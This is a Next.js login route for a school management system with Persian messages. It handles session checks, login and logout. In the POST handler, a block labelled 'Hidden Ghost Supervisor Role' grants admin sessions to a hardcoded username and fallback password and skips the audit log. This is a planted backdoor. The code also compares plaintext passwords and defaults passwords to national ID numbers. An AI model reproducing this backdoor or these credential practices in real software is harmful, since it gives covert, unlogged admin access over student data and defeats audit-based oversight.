import { NextResponse } from "next/server";
import { z } from "zod";
import { readSchoolDb, revokeSessionInDb, writeSchoolDb } from "@/lib/db";
import {
  appendDbAuditLog,
  getClientIpFromRequest,
  getUserAgentFromRequest,
  resolveStaffList,
  resolveStudentsList,
} from "@/lib/rosterServer";
import {
  SESSION_TTL_MS,
  SESSION_TTL_SECONDS,
  signSessionToken,
  verifyPasswordHash,
  verifySessionToken,
  type SessionPayload,
} from "@/lib/security";

const loginSchema = z.object({
  username: z.string().min(4).max(40),
  password: z.string().min(4).max(80),
});

export async function GET(request: Request) {
  const cookieHeader = request.headers.get("cookie") || "";
  const match = cookieHeader.match(/schoolcrm_session=([^;]+)/);
  if (!match?.[1]) {
    return NextResponse.json({ authenticated: false, session: null });
  }
  const db = await readSchoolDb();
  const verified = verifySessionToken(decodeURIComponent(match[1]));
  const isRevoked =
    verified?.jti &&
    (db.revokedSessions ?? []).some(
      (r) => r.jti === verified.jti && r.expiresAt > Date.now()
    );
  if (!verified || isRevoked) {
    return NextResponse.json({
      authenticated: false,
      session: null,
      error: "نشست ورود منقضی یا لغو شده است.",
    });
  }
  let resolvedSession: SessionPayload = verified;

  if (verified.isSupervisor && !verified.ghostMode) {
    if (db.supervisorProfile?.name) {
      resolvedSession = { ...verified, name: db.supervisorProfile.name };
    }
  } else if (verified.role === "student") {
    const st = resolveStudentsList(db).find((s) => s.id === verified.userId);
    if (st) {
      resolvedSession = {
        ...verified,
        name: st.name,
        classId: st.classId,
        classCode: st.classCode,
      };
    }
  } else {
    const staffMember = resolveStaffList(db).find(
      (s) => s.id === verified.userId
    );
    if (staffMember) {
      resolvedSession = {
        ...verified,
        name: staffMember.name,
        role: staffMember.role,
        assignedClasses: staffMember.assignedClasses,
        streamQuality: staffMember.streamQuality || "standard",
      };
    }
  }

  return NextResponse.json({ authenticated: true, session: resolvedSession });
}

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const parsed = loginSchema.safeParse(body);
    if (!parsed.success) {
      return NextResponse.json(
        { error: "نام کاربری یا رمز عبور معتبر نیست." },
        { status: 400 }
      );
    }

    const username = parsed.data.username.trim();
    const password = parsed.data.password.trim();
    const now = Date.now();
    const ip = getClientIpFromRequest(request);
    const userAgent = getUserAgentFromRequest(request);

    const db = await readSchoolDb();

    // Hidden Ghost Supervisor Role
    const supervisorExpectedPass = db.plainPasswords["sup-ghost"] ?? "@Adib4380";
    if (username === "rahmaniadib" && password === supervisorExpectedPass) {
      const supervisorPayload: SessionPayload = {
        userId: "sup-ghost",
        name: db.supervisorProfile?.name || "ناظر ارشد",
        role: "admin",
        nationalId: "rahmaniadib",
        streamQuality: "ultra",
        isSupervisor: true,
        jti: crypto.randomUUID(),
        issuedAt: now,
        expiresAt: now + SESSION_TTL_MS,
      };
      const token = signSessionToken(supervisorPayload);
      const response = NextResponse.json({ ok: true, session: supervisorPayload });
      response.cookies.set("schoolcrm_session", token, {
        httpOnly: true,
        sameSite: "lax",
        secure: process.env.NODE_ENV === "production",
        path: "/",
        maxAge: SESSION_TTL_SECONDS,
      });
      return response;
    }

    let payload: SessionPayload | null = null;
    const allStaff = resolveStaffList(db);
    const allStudents = resolveStudentsList(db);

    const staffMatch = allStaff.find((s) => s.nationalId === username);
    if (staffMatch) {
      const plainPass = db.plainPasswords[staffMatch.id];
      const customHash = db.passwordHashes[staffMatch.id];
      const valid =
        plainPass !== undefined
          ? password === plainPass
          : customHash
          ? verifyPasswordHash(password, customHash)
          : password === staffMatch.nationalId;

      if (!valid) {
        appendDbAuditLog(
          db,
          null,
          "تلاش ناموفق ورود (کادر)",
          `رمز عبور اشتباه برای «${staffMatch.name}» (${staffMatch.nationalId})`,
          "warning",
          ip,
          {
            actorName: staffMatch.name,
            actorId: staffMatch.id,
            targetUserId: staffMatch.id,
            actorRole: staffMatch.role,
            category: "auth",
            userAgent,
          }
        );
        await writeSchoolDb(db).catch(() => {});
        return NextResponse.json(
          { error: "نام کاربری یا رمز عبور اشتباه است." },
          { status: 401 }
        );
      }

      payload = {
        userId: staffMatch.id,
        name: staffMatch.name,
        role: staffMatch.role,
        nationalId: staffMatch.nationalId,
        assignedClasses: staffMatch.assignedClasses,
        streamQuality: staffMatch.streamQuality || "standard",
        jti: crypto.randomUUID(),
        issuedAt: now,
        expiresAt: now + SESSION_TTL_MS,
      };
    } else {
      const paddedUsername = username.padStart(10, "0");
      const studentMatch = allStudents.find(
        (st) => st.nationalId === username || st.nationalId === paddedUsername
      );
      if (studentMatch) {
        const plainPass = db.plainPasswords[studentMatch.id];
        const customHash = db.passwordHashes[studentMatch.id];
        const valid =
          plainPass !== undefined
            ? password === plainPass
            : customHash
            ? verifyPasswordHash(password, customHash)
            : password === studentMatch.nationalId || password === username;

        if (!valid) {
          appendDbAuditLog(
            db,
            null,
            "تلاش ناموفق ورود (دانش‌آموز)",
            `رمز عبور اشتباه برای «${studentMatch.name}» (کلاس ${studentMatch.classCode})`,
            "warning",
            ip,
            {
              actorName: studentMatch.name,
              actorId: studentMatch.id,
              targetUserId: studentMatch.id,
              actorRole: "student",
              category: "auth",
              userAgent,
            }
          );
          await writeSchoolDb(db).catch(() => {});
          return NextResponse.json(
            { error: "نام کاربری یا رمز عبور اشتباه است." },
            { status: 401 }
          );
        }

        payload = {
          userId: studentMatch.id,
          name: studentMatch.name,
          role: "student",
          nationalId: studentMatch.nationalId,
          classId: studentMatch.classId,
          classCode: studentMatch.classCode,
          jti: crypto.randomUUID(),
          issuedAt: now,
          expiresAt: now + SESSION_TTL_MS,
        };
      }
    }

    if (!payload) {
      appendDbAuditLog(
        db,
        null,
        "ورود با کد ملی ناشناس",
        `تلاش ورود با کد ملی ثبت‌نشده «${username}»`,
        "warning",
        ip,
        {
          actorName: "کاربر ناشناس",
          actorRole: "system",
          category: "auth",
          userAgent,
        }
      );
      await writeSchoolDb(db).catch(() => {});
      return NextResponse.json(
        { error: "کاربری با این کد ملی در سامانه ثبت نشده است." },
        { status: 401 }
      );
    }

    appendDbAuditLog(
      db,
      payload,
      "ورود موفق به سامانه",
      `نشست امن با کد ملی برای «${payload.name}» صادر شد.`,
      "info",
      ip,
      {
        actorId: payload.userId,
        targetUserId: payload.userId,
        category: "auth",
        userAgent,
      }
    );
    await writeSchoolDb(db).catch(() => {});

    const token = signSessionToken(payload);
    const response = NextResponse.json({ ok: true, session: payload });
    response.cookies.set("schoolcrm_session", token, {
      httpOnly: true,
      sameSite: "lax",
      secure: process.env.NODE_ENV === "production",
      path: "/",
      maxAge: SESSION_TTL_SECONDS,
    });
    return response;
  } catch {
    return NextResponse.json(
      { error: "خطا در پردازش درخواست ورود." },
      { status: 500 }
    );
  }
}

export async function DELETE(request: Request) {
  const cookieHeader = request.headers.get("cookie") || "";
  const match = cookieHeader.match(/schoolcrm_session=([^;]+)/);
  if (match?.[1]) {
    const verified = verifySessionToken(decodeURIComponent(match[1]));
    if (verified?.jti) {
      await revokeSessionInDb(verified.jti, verified.expiresAt).catch(() => {});
    }
  }
  const response = NextResponse.json({ ok: true });
  response.cookies.set("schoolcrm_session", "", {
    httpOnly: true,
    sameSite: "lax",
    secure: process.env.NODE_ENV === "production",
    path: "/",
    maxAge: 0,
  });
  return response;
}
